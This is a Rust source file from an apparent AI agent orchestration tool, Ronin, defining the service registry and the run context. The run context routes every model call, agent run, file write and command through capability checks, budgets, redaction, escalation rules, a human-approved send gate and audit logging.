//! [`Services`] (the wired-up providers) and [`RunContext`] (the only way a mode reaches them).
//!
//! Every provider call a mode makes passes through here, which is where the mode contract,
//! budgets, circuit breakers, redaction, the escalation rules, the send gate and the audit log
//! are applied. A mode cannot skip them because it is never handed the raw providers.

use std::collections::HashMap;
use std::future::Future;
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Instant;

use serde::Serialize;
use serde::de::DeserializeOwned;
use serde_json::{Value, json};
use tokio::sync::broadcast;
use tracing::{Instrument, field, info_span};

use crate::artifact::{Artifact, ArtifactContent, ArtifactKind};
use crate::audit::{Actor, AuditAction, AuditEntry};
use crate::budget::{BudgetExceeded, BudgetTracker, Usage, Usd};
use crate::circuit::{CircuitBreaker, CircuitBreakerConfig, CircuitState};
use crate::draft::{ChannelKind, Draft};
use crate::events::{self, Change, Watched};
use crate::hashing::sha256_hex;
use crate::ids::{DraftId, MemoryId};
use crate::memory::{MemoryRecord, RecallHit, RecallQuery};
use crate::mode::{Capability, ModeKind};
use crate::policy::{Approval, GateDecision, Principal, SendGate, SendPolicyConfig};
use crate::repo::{RepoRef, ScmKind};
use crate::report::{Escalation, EscalationTrigger, RunTerminator, TerminatorStatus};
use crate::run::{Checkpoint, IdempotencyKey, Run, RunState, Step, StepStatus};
use crate::safety::{ChangeRisk, FileClass};
use crate::secret::Redactor;
use crate::task::{Task, TrackerKind};
use crate::time::now;
use crate::traits::agent::{AgentOutcome, AgentTask, CodingAgent};
use crate::traits::comm::{CommChannel, OutboundMessage};
use crate::traits::llm::{ChatRequest, ChatResponse, LlmProvider};
use crate::traits::memory::Memory;
use crate::traits::scm::{
    CommitId, CommitSpec, DiffStat, FileChange, FileChurn, PrRequest, PullRequest, ScmProvider, Worktree,
    task_branch_name,
};
use crate::traits::store::NoSqlStore;
use crate::traits::tracker::IssueTracker;
use crate::traits::workspace::{CommandOutput, CommandSpec, SearchHit, Workspace};
use crate::workspace::{LocalWorkspace, RelPath, check_command};
use crate::{Result, RoninError, lock};

/// The providers one Ronin process runs with. Built once at startup and shared.
pub struct Services {
    pub llm: Arc<dyn LlmProvider>,
    pub memory: Arc<dyn Memory>,
    pub store: Arc<dyn NoSqlStore>,
    pub gate: SendGate,
    pub redactor: Redactor,
    /// File and process access in worktrees. Policy is applied by `RunContext`, not here.
    pub workspace: Arc<dyn Workspace>,
    trackers: HashMap<TrackerKind, Arc<dyn IssueTracker>>,
    scms: HashMap<ScmKind, Arc<dyn ScmProvider>>,
    channels: HashMap<ChannelKind, Arc<dyn CommChannel>>,
    agents: HashMap<String, Arc<dyn CodingAgent>>,
    /// Model per mode (`provider:model` or a bare model) for requests that name none.
    mode_models: HashMap<ModeKind, String>,
    breaker_config: CircuitBreakerConfig,
    breakers: Mutex<HashMap<String, Arc<CircuitBreaker>>>,
    /// Every write to `store`, as it happens ([`Services::subscribe`]).
    changes: broadcast::Sender<Change>,
}

impl Services {
    /// Starts with `send_policy = draft_only`. `store` is wrapped so its writes are announced to
    /// [`Services::subscribe`]rs.
    pub fn new(llm: Arc<dyn LlmProvider>, memory: Arc<dyn Memory>, store: Arc<dyn NoSqlStore>) -> Self {
        let (changes, _) = broadcast::channel(events::CAPACITY);
        Self {
            llm,
            memory,
            store: Arc::new(Watched::new(store, changes.clone())),
            changes,
            gate: SendGate::default(),
            redactor: Redactor::new(),
            workspace: Arc::new(LocalWorkspace::new()),
            trackers: HashMap::new(),
            scms: HashMap::new(),
            channels: HashMap::new(),
            agents: HashMap::new(),
            mode_models: HashMap::new(),
            breaker_config: CircuitBreakerConfig::default(),
            breakers: Mutex::new(HashMap::new()),
        }
    }

    /// Changes to the store from now on, as they happen. A listener that falls more than
    /// [`events::CAPACITY`] behind gets `Lagged` and should re-read what it shows.
    pub fn subscribe(&self) -> broadcast::Receiver<Change> {
        self.changes.subscribe()
    }

    #[must_use]
    pub fn with_tracker(mut self, tracker: Arc<dyn IssueTracker>) -> Self {
        self.trackers.insert(tracker.kind(), tracker);
        self
    }

    #[must_use]
    pub fn with_scm(mut self, scm: Arc<dyn ScmProvider>) -> Self {
        self.scms.insert(scm.kind(), scm);
        self
    }

    #[must_use]
    pub fn with_channel(mut self, channel: Arc<dyn CommChannel>) -> Self {
        self.channels.insert(channel.kind(), channel);
        self
    }

    #[must_use]
    pub fn with_agent(mut self, agent: Arc<dyn CodingAgent>) -> Self {
        self.agents.insert(agent.name().to_string(), agent);
        self
    }

    /// The model a mode uses when its requests name none.
    #[must_use]
    pub fn with_mode_model(mut self, mode: ModeKind, model: impl Into<String>) -> Self {
        self.mode_models.insert(mode, model.into());
        self
    }

    pub fn mode_model(&self, mode: ModeKind) -> Option<&str> {
        self.mode_models.get(&mode).map(String::as_str)
    }

    pub fn agent(&self, name: &str) -> Result<Arc<dyn CodingAgent>> {
        self.agents
            .get(name)
            .cloned()
            .ok_or_else(|| RoninError::Config(format!("no coding agent `{name}` configured")))
    }

    pub fn agents(&self) -> impl Iterator<Item = &Arc<dyn CodingAgent>> {
        self.agents.values()
    }

    #[must_use]
    pub fn with_send_policy(mut self, config: SendPolicyConfig) -> Self {
        self.gate = SendGate::new(config);
        self
    }

    #[must_use]
    pub fn with_redactor(mut self, redactor: Redactor) -> Self {
        self.redactor = redactor;
        self
    }

    #[must_use]
    pub fn with_breaker_config(mut self, config: CircuitBreakerConfig) -> Self {
        self.breaker_config = config;
        self
    }

    #[must_use]
    pub fn with_workspace(mut self, workspace: Arc<dyn Workspace>) -> Self {
        self.workspace = workspace;
        self
    }

    pub fn tracker(&self, kind: TrackerKind) -> Result<Arc<dyn IssueTracker>> {
        self.trackers
            .get(&kind)
            .cloned()
            .ok_or_else(|| RoninError::Config(format!("no `{kind}` issue tracker configured")))
    }

    pub fn trackers(&self) -> impl Iterator<Item = &Arc<dyn IssueTracker>> {
        self.trackers.values()
    }

    pub fn scm(&self, kind: ScmKind) -> Result<Arc<dyn ScmProvider>> {
        self.scms
            .get(&kind)
            .cloned()
            .ok_or_else(|| RoninError::Config(format!("no `{kind}` SCM provider configured")))
    }

    pub fn channel(&self, kind: ChannelKind) -> Option<Arc<dyn CommChannel>> {
        self.channels.get(&kind).cloned()
    }

    /// One breaker per provider name, shared by every run in the process.
    pub fn breaker(&self, name: &str) -> Arc<CircuitBreaker> {
        Arc::clone(
            lock(&self.breakers)
                .entry(name.to_string())
                .or_insert_with(|| Arc::new(CircuitBreaker::new(name, self.breaker_config.clone()))),
        )
    }

    async fn audit_draft(&self, actor: Actor, action: AuditAction, draft: &Draft, details: Value) -> Result<()> {
        let mut entry = AuditEntry::new(actor, action, draft.target.to_string()).with_details(details);
        entry.run_id = draft.run_id;
        entry.task_id = draft.task_id;
        self.store.append(entry).await.map(|_| ())
    }

    /// The human approval path (CLI, TUI, dashboard).
    pub async fn approve_draft(&self, id: DraftId, approval: Approval) -> Result<Draft> {
        let mut draft = self.store.get_draft(id).await?;
        let actor = match &approval.principal {
            Principal::Human { id } => Actor::Human { id: id.clone() },
            Principal::Policy { .. } => Actor::System,
        };
        let principal = approval.principal.to_string();
        draft.approve(approval)?;
        self.store.put_draft(&draft).await?;
        self.audit_draft(
            actor,
            AuditAction::DraftApproved,
            &draft,
            json!({ "draft_id": id, "principal": principal }),
        )
        .await?;
        Ok(draft)
    }

    pub async fn reject_draft(&self, id: DraftId, by: &str, note: Option<String>) -> Result<Draft> {
        let mut draft = self.store.get_draft(id).await?;
        draft.reject(by, note.clone())?;
        self.store.put_draft(&draft).await?;
        let actor = Actor::Human { id: by.to_string() };
        self.audit_draft(
            actor,
            AuditAction::DraftRejected,
            &draft,
            json!({ "draft_id": id, "note": note }),
        )
        .await?;
        Ok(draft)
    }

    /// Releases an approved draft through the gate and delivers it. A failed delivery is recorded
    /// on the draft (which then needs re-approval) and returned as an error.
    pub async fn send_draft(&self, id: DraftId, actor: Actor) -> Result<Draft> {
        let mut draft = self.store.get_draft(id).await?;
        let approved = match self.gate.release(&draft) {
            Ok(approved) => approved,
            Err(e) => {
                let details = json!({ "draft_id": id, "reason": e.to_string() });
                self.audit_draft(actor, AuditAction::PolicyDenied, &draft, details)
                    .await?;
                return Err(e);
            }
        };
        let channel = self
            .channel(draft.target.channel)
            .ok_or_else(|| RoninError::Config(format!("no `{}` channel configured", draft.target.channel)))?;
        let breaker = self.breaker(&format!("comm:{}", draft.target.channel));
        match breaker.call(channel.send(&approved)).await {
            Ok(receipt) => {
                let details = json!({ "draft_id": id, "external_id": receipt.external_id, "principal": approved.approval().principal.to_string() });
                draft.mark_sent(receipt)?;
                self.store.put_draft(&draft).await?;
                self.audit_draft(actor, AuditAction::DraftSent, &draft, details).await?;
                Ok(draft)
            }
            Err(e) => {
                let error = self.redactor.scrub(&e.to_string());
                draft.mark_failed(error.clone())?;
                self.store.put_draft(&draft).await?;
                self.audit_draft(
                    actor,
                    AuditAction::DraftFailed,
                    &draft,
                    json!({ "draft_id": id, "error": error }),
                )
                .await?;
                Err(e)
            }
        }
    }
}

/// Cooperative cancellation: checked before every step and provider call.
#[derive(Debug, Clone, Default)]
pub struct CancelHandle(Arc<AtomicBool>);

impl CancelHandle {
    pub fn cancel(&self) {
        self.0.store(true, Ordering::SeqCst);
    }

    pub fn is_cancelled(&self) -> bool {
        self.0.load(Ordering::SeqCst)
    }
}

/// Everything one run of one mode may touch.
/// What [`RunContext::begin_step`] found: a recorded result to reuse, or work to do.
pub enum StepStart<T> {
    Replay(T),
    Run(StepTicket),
}

/// A started step. Hand it back to [`RunContext::finish_step`] with the result; a ticket that is
/// dropped leaves the step `running`, and a resumed run simply retries it.
#[must_use = "pass the ticket to RunContext::finish_step"]
pub struct StepTicket {
    step: Box<Step>,
}

pub struct RunContext {
    run: Run,
    task: Task,
    services: Arc<Services>,
    budget: BudgetTracker,
    cancel: CancelHandle,
    next_step: u32,
    checkpoint_data: Value,
    artifacts: u32,
    drafts: u32,
    sensitive_override: Option<Approval>,
    /// Path → sha256 of the content this run last read or wrote there: the read-before-write
    /// ledger. A write to an existing file must match what was read.
    seen: HashMap<String, String>,
}

/// Dependency lockfiles that package managers rewrite during a build or test run.
/// At most this many changed files are named in a commit's audit entry.
const MAX_RECORDED_FILES: usize = 200;

const LOCKFILES: &[&str] = &[
    "Cargo.lock",
    "package-lock.json",
    "npm-shrinkwrap.json",
    "yarn.lock",
    "pnpm-lock.yaml",
    "bun.lockb",
    "bun.lock",
    "poetry.lock",
    "Pipfile.lock",
    "uv.lock",
    "pdm.lock",
    "go.sum",
    "Gemfile.lock",
    "composer.lock",
    "packages.lock.json",
    "gradle.lockfile",
    "Package.resolved",
    "pubspec.lock",
    "mix.lock",
    "flake.lock",
];

/// A dependency lockfile, which build and test commands regenerate as a side effect.
pub fn is_lockfile(path: &str) -> bool {
    let name = path.rsplit(['/', '\\']).next().unwrap_or(path);
    LOCKFILES.contains(&name)
}

/// The capability a mode lacks to write `path`, if any.
fn missing_write_capability(mode: ModeKind, path: &str) -> Option<(FileClass, Capability)> {
    let class = FileClass::of(path);
    let allowed = match class {
        FileClass::Code => mode.allows(Capability::WriteCode),
        FileClass::Test => mode.allows(Capability::WriteTests),
        // Updating a README next to a feature is part of the feature.
        FileClass::Docs => mode.allows(Capability::WriteDocs) || mode.allows(Capability::WriteCode),
    };
    (!allowed).then(|| (class, class.capability()))
}

impl RunContext {
    /// A fresh context. Use [`RunContext::open`] for a run that may have a checkpoint.
    pub fn new(run: Run, task: Task, services: Arc<Services>) -> Self {
        let budget = BudgetTracker::new(run.budget.clone(), run.usage);
        Self {
            run,
            task,
            services,
            budget,
            cancel: CancelHandle::default(),
            next_step: 0,
            checkpoint_data: Value::Null,
            artifacts: 0,
            drafts: 0,
            sensitive_override: None,
            seen: HashMap::new(),
        }
    }

    /// Restores step numbering and mode data from the last checkpoint, if any.
    pub async fn open(run: Run, task: Task, services: Arc<Services>) -> Result<Self> {
        let checkpoint = services.store.load_checkpoint(run.id).await?;
        let mut ctx = Self::new(run, task, services);
        if let Some(cp) = checkpoint {
            ctx.next_step = cp.next_step;
            ctx.checkpoint_data = cp.data;
        }
        Ok(ctx)
    }

    /// A human's go-ahead for changes the escalation rules would otherwise stop
    /// (`--allow-sensitive`). Recorded in the audit log when used.
    #[must_use]
    pub fn with_sensitive_override(mut self, approval: Approval) -> Self {
        self.sensitive_override = Some(approval);
        self
    }

    /// Whether a human pre-approved sensitive or wide changes for this run.
    pub fn has_sensitive_override(&self) -> bool {
        self.sensitive_override.is_some()
    }

    #[must_use]
    pub fn with_cancel_handle(mut self, cancel: CancelHandle) -> Self {
        self.cancel = cancel;
        self
    }

    pub fn run(&self) -> &Run {
        &self.run
    }

    pub fn task(&self) -> &Task {
        &self.task
    }

    pub fn mode(&self) -> ModeKind {
        self.run.mode
    }

    pub fn services(&self) -> &Arc<Services> {
        &self.services
    }

    pub fn usage(&self) -> Usage {
        self.budget.snapshot()
    }

    pub fn cancel_handle(&self) -> CancelHandle {
        self.cancel.clone()
    }

    /// Mode-defined data from the last checkpoint (`Null` on a fresh run).
    pub fn checkpoint_data(&self) -> &Value {
        &self.checkpoint_data
    }

    /// Redacts every string (keys included) inside a JSON value.
    pub fn redact_json(&self, value: Value) -> Value {
        match value {
            Value::String(s) => Value::String(self.redact(&s)),
            Value::Array(items) => Value::Array(items.into_iter().map(|v| self.redact_json(v)).collect()),
            Value::Object(map) => Value::Object(
                map.into_iter()
                    .map(|(k, v)| (self.redact(&k), self.redact_json(v)))
                    .collect(),
            ),
            other => other,
        }
    }

    pub fn redact(&self, text: &str) -> String {
        self.services.redactor.scrub(text)
    }

    pub fn terminator(&self, status: TerminatorStatus) -> RunTerminator {
        RunTerminator {
            run_id: self.run.id,
            mode: self.run.mode,
            status,
            artifacts: self.artifacts,
            drafts: self.drafts,
        }
    }

    /// Hands the run back (with usage folded in) for the runner to persist.
    pub fn into_run(mut self) -> Run {
        self.run.usage = self.budget.snapshot();
        self.run
    }

    // ---- audit -------------------------------------------------------------------------------

    pub async fn audit(&self, action: AuditAction, subject: impl Into<String>, details: Value) -> Result<()> {
        let entry = AuditEntry::new(
            Actor::Ronin {
                run_id: Some(self.run.id),
            },
            action,
            subject,
        )
        .with_run(self.run.id)
        .with_task(self.task.id)
        .with_details(details);
        self.services.store.append(entry).await.map(|_| ())
    }

    /// For paths that are already failing: an audit hiccup must not mask the original error.
    async fn audit_quietly(&self, action: AuditAction, subject: impl Into<String>, details: Value) {
        if let Err(e) = self.audit(action, subject, details).await {
            tracing::warn!(run = %self.run.id, error = %e, "failed to write audit entry");
        }
    }

    // ---- guards ------------------------------------------------------------------------------

    /// Fails with `CapabilityDenied` (audited) when the mode contract does not include `capability`.
    pub async fn require(&self, capability: Capability) -> Result<()> {
        if self.mode().allows(capability) {
            return Ok(());
        }
        self.audit_quietly(
            AuditAction::PolicyDenied,
            capability.as_str(),
            json!({ "mode": self.mode(), "reason": "outside the mode contract" }),
        )
        .await;
        Err(RoninError::CapabilityDenied {
            mode: self.mode(),
            capability,
        })
    }

    async fn budget_exceeded(&self, exceeded: BudgetExceeded) -> RoninError {
        self.audit_quietly(
            AuditAction::BudgetExceeded,
            exceeded.limit.as_str(),
            json!({ "used": exceeded.used, "max": exceeded.max }),
        )
        .await;
        RoninError::BudgetExceeded(exceeded)
    }

    async fn ensure_live(&self) -> Result<()> {
        if self.cancel.is_cancelled() {
            return Err(RoninError::Cancelled);
        }
        // Cancelled from another process (`ronin runs cancel` while `ronin serve` runs it).
        if let Ok(stored) = self.services.store.get_run(self.run.id).await
            && stored.state == RunState::Cancelled
        {
            self.cancel.cancel();
            return Err(RoninError::Cancelled);
        }
        if let Err(exceeded) = self.budget.check() {
            return Err(self.budget_exceeded(exceeded).await);
        }
        Ok(())
    }

    async fn guarded<T>(&self, breaker: &CircuitBreaker, fut: impl Future<Output = Result<T>>) -> Result<T> {
        let was_open = breaker.state(Instant::now()) == CircuitState::Open;
        let result = breaker.call(fut).await;
        if result.is_err() && !was_open && breaker.state(Instant::now()) == CircuitState::Open {
            self.audit_quietly(AuditAction::CircuitOpened, breaker.name(), Value::Null)
                .await;
        }
        result
    }

    // ---- run lifecycle -----------------------------------------------------------------------

    /// Validates, persists and audits a state change.
    pub async fn transition(&mut self, to: RunState, reason: Option<String>) -> Result<()> {
        let from = self.run.state;
        self.run.transition(to, reason.clone())?;
        self.run.usage = self.budget.snapshot();
        self.services.store.update_run(&self.run).await?;
        self.audit(
            AuditAction::RunTransition,
            format!("{from} -> {to}"),
            json!({ "from": from, "to": to, "reason": reason }),
        )
        .await
    }

    /// Replaces the mode-defined resume data and saves a checkpoint.
    pub async fn checkpoint(&mut self, data: Value) -> Result<()> {
        self.checkpoint_data = data;
        self.save_checkpoint().await
    }

    async fn save_checkpoint(&self) -> Result<()> {
        let checkpoint = Checkpoint {
            run_id: self.run.id,
            state: self.run.state,
            next_step: self.next_step,
            usage: self.budget.snapshot(),
            data: self.checkpoint_data.clone(),
            saved_at: now(),
        };
        self.services.store.save_checkpoint(&checkpoint).await
    }

    /// Runs `work` once per `(run, name, input)`. If a previous attempt of this run already
    /// completed the same step with the same input, its recorded output is returned and `work` is
    /// not called. Outputs must round-trip through JSON.
    pub async fn step<T, I, F, Fut>(&mut self, name: &str, input: &I, work: F) -> Result<T>
    where
        T: Serialize + DeserializeOwned,
        I: Serialize + ?Sized,
        F: FnOnce() -> Fut,
        Fut: Future<Output = Result<T>>,
    {
        match self.begin_step(name, input).await? {
            StepStart::Replay(value) => Ok(value),
            StepStart::Run(ticket) => {
                let result = work().await;
                self.finish_step(ticket, result).await
            }
        }
    }

    /// The two halves of [`RunContext::step`], for work that itself needs the context, such as
    /// an LLM call or a draft:
    ///
    /// ```ignore
    /// let answer = match ctx.begin_step("answer", &evidence).await? {
    ///     StepStart::Replay(answer) => answer,
    ///     StepStart::Run(ticket) => {
    ///         let result = ctx.llm(request).await.map(|r| r.content);
    ///         ctx.finish_step(ticket, result).await?
    ///     }
    /// };
    /// ```
    pub async fn begin_step<T, I>(&mut self, name: &str, input: &I) -> Result<StepStart<T>>
    where
        T: DeserializeOwned,
        I: Serialize + ?Sized,
    {
        self.ensure_live().await?;
        let key = IdempotencyKey::derive(self.run.id, name, input)?;
        let store = Arc::clone(&self.services.store);

        let mut step = match store.get_step(self.run.id, &key).await? {
            Some(done) if done.status == StepStatus::Completed => {
                self.next_step = self.next_step.max(done.index + 1);
                tracing::debug!(run = %self.run.id, step = name, "replaying completed step");
                return Ok(StepStart::Replay(serde_json::from_value(done.output)?));
            }
            Some(previous) => {
                self.next_step = self.next_step.max(previous.index + 1);
                previous
            }
            None => {
                let step = Step::new(self.run.id, self.next_step, name, key);
                self.next_step += 1;
                step
            }
        };

        if let Err(exceeded) = self.budget.record_step() {
            return Err(self.budget_exceeded(exceeded).await);
        }
        step.status = StepStatus::Running;
        step.attempts += 1;
        step.started_at = Some(now());
        step.finished_at = None;
        step.error = None;
        store.save_step(&step).await?;
        Ok(StepStart::Run(StepTicket { step: Box::new(step) }))
    }

    /// Records the outcome of a step started with [`RunContext::begin_step`] and passes it on.
    pub async fn finish_step<T: Serialize>(&mut self, ticket: StepTicket, result: Result<T>) -> Result<T> {
        let mut step = *ticket.step;
        let store = Arc::clone(&self.services.store);
        match result {
            Ok(value) => {
                step.output = serde_json::to_value(&value)?;
                step.status = StepStatus::Completed;
                step.finished_at = Some(now());
                store.save_step(&step).await?;
                self.save_checkpoint().await?;
                Ok(value)
            }
            Err(e) => {
                let error = self.redact(&e.to_string());
                step.status = StepStatus::Failed;
                step.error = Some(error.clone());
                step.finished_at = Some(now());
                store.save_step(&step).await?;
                self.audit_quietly(
                    AuditAction::StepFailed,
                    &step.name,
                    json!({ "index": step.index, "error": error }),
                )
                .await;
                Err(e)
            }
        }
    }

    // ---- LLM ---------------------------------------------------------------------------------

    /// Redacts the prompt, checks the budget, calls through the `llm` breaker and records spend.
    /// Traced as `ronin.llm` with the model, tokens and cost (never the prompt).
    pub async fn llm(&mut self, request: ChatRequest) -> Result<ChatResponse> {
        let span = info_span!(
            "ronin.llm",
            model = field::Empty,
            prompt_tokens = field::Empty,
            completion_tokens = field::Empty,
            cost_usd = field::Empty
        );
        let result = self.llm_inner(request).instrument(span.clone()).await;
        if let Ok(response) = &result {
            span.record("model", response.model.as_str());
            span.record("prompt_tokens", response.usage.prompt_tokens);
            span.record("completion_tokens", response.usage.completion_tokens);
            span.record("cost_usd", response.cost.to_string().as_str());
        }
        result
    }

    async fn llm_inner(&mut self, mut request: ChatRequest) -> Result<ChatResponse> {
        self.ensure_live().await?;
        if let Err(exceeded) = self.budget.check_before_llm() {
            return Err(self.budget_exceeded(exceeded).await);
        }
        for message in &mut request.messages {
            message.content = self.services.redactor.scrub(&message.content);
        }
        if request.model.is_none() {
            request.model = self.services.mode_model(self.mode()).map(str::to_string);
        }
        let breaker = self.services.breaker("llm");
        let llm = Arc::clone(&self.services.llm);
        let response = self.guarded(&breaker, llm.complete(request)).await?;
        let recorded = self.budget.record_llm(&response.usage, response.cost);
        self.run.usage = self.budget.snapshot();
        if let Err(exceeded) = recorded {
            return Err(self.budget_exceeded(exceeded).await);
        }
        Ok(response)
    }

    // ---- coding agents -----------------------------------------------------------------------

    /// Hands a task to an external coding agent in `worktree`. Requires a write capability; the
    /// mode contract is enforced afterwards on the real diff at commit. The prompt and rules are
    /// redacted, the cost cap is lowered to what the run budget has left, the call goes through
    /// the agent's circuit breaker, and its cost is recorded like a model call.
    pub async fn run_agent(&mut self, worktree: &Worktree, agent: &str, mut task: AgentTask) -> Result<AgentOutcome> {
        let span = info_span!(
            "ronin.agent",
            agent,
            turns = field::Empty,
            cost_usd = field::Empty,
            end = field::Empty
        );
        let result = self
            .run_agent_inner(worktree, agent, &mut task)
            .instrument(span.clone())
            .await;
        if let Ok(outcome) = &result {
            span.record("turns", outcome.turns);
            span.record("cost_usd", outcome.cost.to_string().as_str());
            span.record("end", outcome.end.as_str());
        }
        result
    }

    async fn run_agent_inner(&mut self, worktree: &Worktree, name: &str, task: &mut AgentTask) -> Result<AgentOutcome> {
        let mode = self.mode();
        if ![Capability::WriteCode, Capability::WriteTests, Capability::WriteDocs]
            .iter()
            .any(|c| mode.allows(*c))
        {
            return Err(RoninError::CapabilityDenied {
                mode,
                capability: Capability::WriteCode,
            });
        }
        self.ensure_live().await?;
        if let Err(exceeded) = self.budget.check_before_llm() {
            return Err(self.budget_exceeded(exceeded).await);
        }
        for command in &task.allowed_commands {
            check_command(command)?;
        }
        if let Some(max) = self.budget.budget().max_cost {
            let left = Usd::from_micros(max.micros().saturating_sub(self.budget.snapshot().cost.micros()));
            if task.max_cost == Usd::ZERO || left < task.max_cost {
                task.max_cost = left;
            }
        }
        task.prompt = self.services.redactor.scrub(&task.prompt);
        task.rules = self.services.redactor.scrub(&task.rules);
        let agent = self.services.agent(name)?;
        let breaker = self.services.breaker(&format!("agent:{name}"));
        let outcome = self.guarded(&breaker, agent.run(worktree, task)).await?;
        self.audit(
            AuditAction::AgentRun,
            &worktree.branch,
            json!({
                "agent": name,
                "end": outcome.end,
                "turns": outcome.turns,
                "cost_usd": outcome.cost.to_string(),
                "model": outcome.model,
                "denied": outcome.denied.len(),
            }),
        )
        .await?;
        let recorded = self.budget.record_llm(&outcome.usage, outcome.cost);
        self.run.usage = self.budget.snapshot();
        if let Err(exceeded) = recorded {
            return Err(self.budget_exceeded(exceeded).await);
        }
        let mut outcome = outcome;
        outcome.result = self.redact(&outcome.result);
        Ok(outcome)
    }

    // ---- memory ------------------------------------------------------------------------------

    pub async fn recall(&self, query: &RecallQuery) -> Result<Vec<RecallHit>> {
        self.require(Capability::ReadMemory).await?;
        self.ensure_live().await?;
        let breaker = self.services.breaker("memory");
        self.guarded(&breaker, self.services.memory.recall(query)).await
    }

    /// Memory outlives the run and is fed back into prompts, so text is redacted first.
    pub async fn remember(&self, mut records: Vec<MemoryRecord>) -> Result<Vec<MemoryId>> {
        self.require(Capability::WriteMemory).await?;
        for record in &mut records {
            record.text = self.redact(&record.text);
        }
        let breaker = self.services.breaker("memory");
        self.guarded(&breaker, self.services.memory.remember(records)).await
    }

    // ---- tracker -----------------------------------------------------------------------------

    pub async fn tracker(&self) -> Result<Arc<dyn IssueTracker>> {
        self.require(Capability::ReadTracker).await?;
        self.services.tracker(self.task.external.tracker)
    }

    // ---- repository --------------------------------------------------------------------------

    pub fn repo(&self) -> Result<&RepoRef> {
        self.run.repo.as_ref().ok_or_else(|| {
            RoninError::escalation(
                Escalation::new(
                    format!("{} has no repository", self.task.key()),
                    "a repository mapping for this project in config.toml",
                    "looked for a repo on the task and the run",
                    "add the mapping and re-queue the run",
                )
                .with_trigger(EscalationTrigger::MissingAccess),
            )
        })
    }

    fn scm_for(&self, repo: &RepoRef) -> Result<(Arc<dyn ScmProvider>, Arc<CircuitBreaker>)> {
        let scm = self.services.scm(repo.provider)?;
        let breaker = self.services.breaker(&format!("scm:{}", repo.provider));
        Ok((scm, breaker))
    }

    pub async fn prepare_worktree(&self) -> Result<Worktree> {
        self.require(Capability::ReadRepo).await?;
        self.ensure_live().await?;
        let repo = self.repo()?.clone();
        let (scm, breaker) = self.scm_for(&repo)?;
        let mut branch = task_branch_name(self.mode(), self.task.key(), &self.task.title);
        let mut key = self.task.key().to_string();
        // A dry run edits a scratch worktree of its own, so its uncommitted changes never become
        // the starting point of a real run.
        if self.run.dry_run {
            branch.push_str("-dry-run");
            key.push_str("-dry-run");
        }
        self.guarded(&breaker, scm.prepare_worktree(&repo, &key, &branch)).await
    }

    pub async fn diff(&self, worktree: &Worktree) -> Result<DiffStat> {
        self.require(Capability::ReadRepo).await?;
        let (scm, breaker) = self.scm_for(&worktree.repo)?;
        self.guarded(&breaker, scm.diff(worktree)).await
    }

    // ---- worktree files and commands ---------------------------------------------------------

    /// Reads a worktree file (`None` if absent) and records it in the read-before-write ledger.
    pub async fn read_file(&mut self, worktree: &Worktree, path: &str) -> Result<Option<String>> {
        self.require(Capability::ReadRepo).await?;
        self.ensure_live().await?;
        let rel = RelPath::new(path)?;
        let content = self.services.workspace.read(worktree, &rel).await?;
        self.seen
            .insert(rel.to_string(), content.as_deref().map_or_else(String::new, sha256_hex));
        Ok(content)
    }

    pub async fn list_files(&self, worktree: &Worktree, limit: usize) -> Result<Vec<String>> {
        self.require(Capability::ReadRepo).await?;
        self.services.workspace.list(worktree, limit).await
    }

    pub async fn search_files(&self, worktree: &Worktree, needle: &str, limit: usize) -> Result<Vec<SearchHit>> {
        self.require(Capability::ReadRepo).await?;
        let mut hits = self.services.workspace.search(worktree, needle, limit).await?;
        for hit in &mut hits {
            hit.text = self.redact(&hit.text);
        }
        Ok(hits)
    }

    /// Writes a worktree file, after checking, in order:
    ///
    /// 1. the path stays in the worktree and out of `.git`;
    /// 2. the mode may write this class of file (Tester: tests only, Docs: docs only);
    /// 3. the path is not in a sensitive area (auth, payments, migrations, CI secrets, public
    ///    API) unless a human pre-approved the run: such a change escalates before it is made;
    /// 4. an existing file was read by this run and has not changed since (read before write).
    pub async fn write_file(&mut self, worktree: &Worktree, path: &str, content: &str) -> Result<()> {
        self.ensure_live().await?;
        let rel = RelPath::new(path)?;
        let mode = self.mode();
        if let Some((class, capability)) = missing_write_capability(mode, rel.as_str()) {
            self.audit_quietly(
                AuditAction::PolicyDenied,
                rel.as_str(),
                json!({ "mode": mode, "file_class": class, "reason": "outside the mode contract" }),
            )
            .await;
            return Err(RoninError::CapabilityDenied { mode, capability });
        }
        let risk = ChangeRisk::assess([rel.as_str()]);
        if !risk.areas.is_empty() && self.sensitive_override.is_none() {
            self.audit_quietly(
                AuditAction::Escalated,
                self.task.key(),
                json!({ "reasons": risk.reasons(), "path": rel.as_str() }),
            )
            .await;
            return Err(RoninError::escalation(Escalation::from_change_risk(&risk)));
        }
        let current = self.services.workspace.read(worktree, &rel).await?;
        if let Some(current) = &current {
            match self.seen.get(rel.as_str()) {
                Some(hash) if *hash == sha256_hex(current) => {}
                Some(_) => {
                    return Err(RoninError::PolicyDenied(format!(
                        "`{rel}` changed since this run read it; read it again before writing"
                    )));
                }
                None => return Err(RoninError::PolicyDenied(format!("read `{rel}` before writing it"))),
            }
        }
        self.services.workspace.write(worktree, &rel, content).await?;
        let hash = sha256_hex(content);
        self.seen.insert(rel.to_string(), hash.clone());
        self.audit(
            AuditAction::FileWritten,
            rel.as_str(),
            json!({ "created": current.is_none(), "bytes": content.len(), "sha256": hash }),
        )
        .await
    }

    /// Runs one program in the worktree, under the command policy. Output is redacted. A
    /// non-zero exit is a normal result, not an error: the caller decides what failure means.
    pub async fn run_command(&mut self, worktree: &Worktree, command: &CommandSpec) -> Result<CommandOutput> {
        let span = info_span!("ronin.command", program = %command.program, exit_code = field::Empty);
        let result = self.run_command_inner(worktree, command).instrument(span.clone()).await;
        if let Ok(output) = &result
            && let Some(code) = output.exit_code
        {
            span.record("exit_code", code);
        }
        result
    }

    async fn run_command_inner(&mut self, worktree: &Worktree, command: &CommandSpec) -> Result<CommandOutput> {
        self.require(Capability::RunCommands).await?;
        self.ensure_live().await?;
        if let Err(e) = check_command(command) {
            self.audit_quietly(
                AuditAction::PolicyDenied,
                command.to_string(),
                json!({ "reason": e.to_string() }),
            )
            .await;
            return Err(e);
        }
        let mut output = self.services.workspace.exec(worktree, command).await?;
        output.stdout = self.redact(&output.stdout);
        output.stderr = self.redact(&output.stderr);
        self.audit(
            AuditAction::CommandRun,
            self.redact(&command.to_string()),
            json!({
                "exit_code": output.exit_code,
                "timed_out": output.timed_out,
                "duration_ms": output.duration_ms,
            }),
        )
        .await?;
        Ok(output)
    }

